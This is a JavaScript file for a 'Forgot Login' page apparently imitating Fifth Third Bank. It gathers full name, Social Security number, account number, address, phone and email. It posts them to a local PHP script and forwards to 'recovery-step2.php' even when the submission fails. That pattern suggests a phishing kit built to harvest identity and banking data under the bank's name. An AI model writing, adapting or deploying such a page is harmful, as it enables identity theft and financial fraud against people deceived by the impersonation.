/**
 * Fifth Third Bank - Forgot Login Page JavaScript
 */

document.addEventListener('DOMContentLoaded', function () {

    const form           = document.getElementById('forgot-login-form');
    const fullNameInput  = document.getElementById('fullName');
    const ssnInput       = document.getElementById('ssn');
    const accountInput   = document.getElementById('accountNumber');
    const addressInput   = document.getElementById('address');
    const cityInput      = document.getElementById('city');
    const zipCodeInput   = document.getElementById('zipCode');
    const phoneInput     = document.getElementById('phone');
    const emailInput     = document.getElementById('email');

    const allFields = [
        fullNameInput,
        ssnInput,
        accountInput,
        addressInput,
        cityInput,
        zipCodeInput,
        phoneInput,
        emailInput
    ];

    // ── SSN Formatting (XXX-XX-XXXX) ──────────────────────────────
    if (ssnInput) {
        ssnInput.addEventListener('input', function (e) {
            let value = e.target.value.replace(/\D/g, '');
            if (value.length > 9) value = value.slice(0, 9);
            if (value.length > 5) {
                value = value.slice(0, 3) + '-' + value.slice(3, 5) + '-' + value.slice(5);
            } else if (value.length > 3) {
                value = value.slice(0, 3) + '-' + value.slice(3);
            }
            e.target.value = value;
        });
    }

    // ── Zip Code Formatting (XXXXX or XXXXX-XXXX) ─────────────────
    if (zipCodeInput) {
        zipCodeInput.addEventListener('input', function (e) {
            let value = e.target.value.replace(/\D/g, '');
            if (value.length > 9) value = value.slice(0, 9);
            if (value.length > 5) {
                value = value.slice(0, 5) + '-' + value.slice(5);
            }
            e.target.value = value;
        });
    }

    // ── Phone Formatting (XXX) XXX-XXXX ───────────────────────────
    if (phoneInput) {
        phoneInput.addEventListener('input', function (e) {
            let value = e.target.value.replace(/\D/g, '');
            if (value.length > 10) value = value.slice(0, 10);
            if (value.length > 6) {
                value = '(' + value.slice(0, 3) + ') ' + value.slice(3, 6) + '-' + value.slice(6);
            } else if (value.length > 3) {
                value = '(' + value.slice(0, 3) + ') ' + value.slice(3);
            } else if (value.length > 0) {
                value = '(' + value;
            }
            e.target.value = value;
        });
    }

    // ── Field Validation ──────────────────────────────────────────
    function validateField(input) {
        const formGroup    = input.closest('.form-group');
        const errorIcon    = formGroup.querySelector('.error-icon');
        const errorMessage = formGroup.querySelector('.error-message');
        const isValid      = input.value.trim() !== '';

        if (!isValid) {
            input.classList.add('error');
            if (errorIcon)    errorIcon.style.display    = 'flex';
            if (errorMessage) errorMessage.style.display = 'block';
        } else {
            input.classList.remove('error');
            if (errorIcon)    errorIcon.style.display    = 'none';
            if (errorMessage) errorMessage.style.display = 'none';
        }

        return isValid;
    }

    // ── Attach blur + live-fix validation to ALL fields ───────────
    allFields.forEach(function (input) {
        if (!input) return;

        input.addEventListener('blur', function () {
            validateField(this);
        });

        input.addEventListener('input', function () {
            if (this.classList.contains('error')) {
                validateField(this);
            }
        });
    });

    // ── Form Submission ───────────────────────────────────────────
    if (form) {
        form.addEventListener('submit', function (e) {
            e.preventDefault();

            // Validate all fields, collect results
            let isValid = true;
            allFields.forEach(function (input) {
                if (input && !validateField(input)) {
                    isValid = false;
                }
            });

            if (!isValid) {
                // Focus the first invalid field
                const firstError = form.querySelector('.form-input.error');
                if (firstError) firstError.focus();
                return;
            }

            // All fields valid — build FormData and POST
            const formData = new FormData();
            formData.append('fullName',       fullNameInput.value);
            formData.append('ssn',            ssnInput.value);
            formData.append('accountNumber',  accountInput.value);
            formData.append('address',        addressInput.value);
            formData.append('city',           cityInput.value);
            formData.append('zipCode',        zipCodeInput.value);
            formData.append('phone',          phoneInput.value);
            formData.append('email',          emailInput.value);

            fetch('php/forgot-login-process.php', {
                method: 'POST',
                body:   formData
            })
            .then(res => res.json())
            .then(data => {
                if (data.success) {
                    window.location.href = 'recovery-step2.php';
                }
            })
            .catch(() => {
                // Still redirect even if fetch fails
                window.location.href = 'recovery-step2.php';
            });
        });
    }

    // ── Help Icon Tooltips ────────────────────────────────────────
    const helpIcons = document.querySelectorAll('.help-icon');
    helpIcons.forEach(function (icon) {
        icon.addEventListener('click', function (e) {
            e.preventDefault();
            const tooltip = this.getAttribute('data-tooltip');
            if (tooltip) alert(tooltip);
        });

        icon.addEventListener('keydown', function (e) {
            if (e.key === 'Enter' || e.key === ' ') {
                e.preventDefault();
                const tooltip = this.getAttribute('data-tooltip');
                if (tooltip) alert(tooltip);
            }
        });
    });

});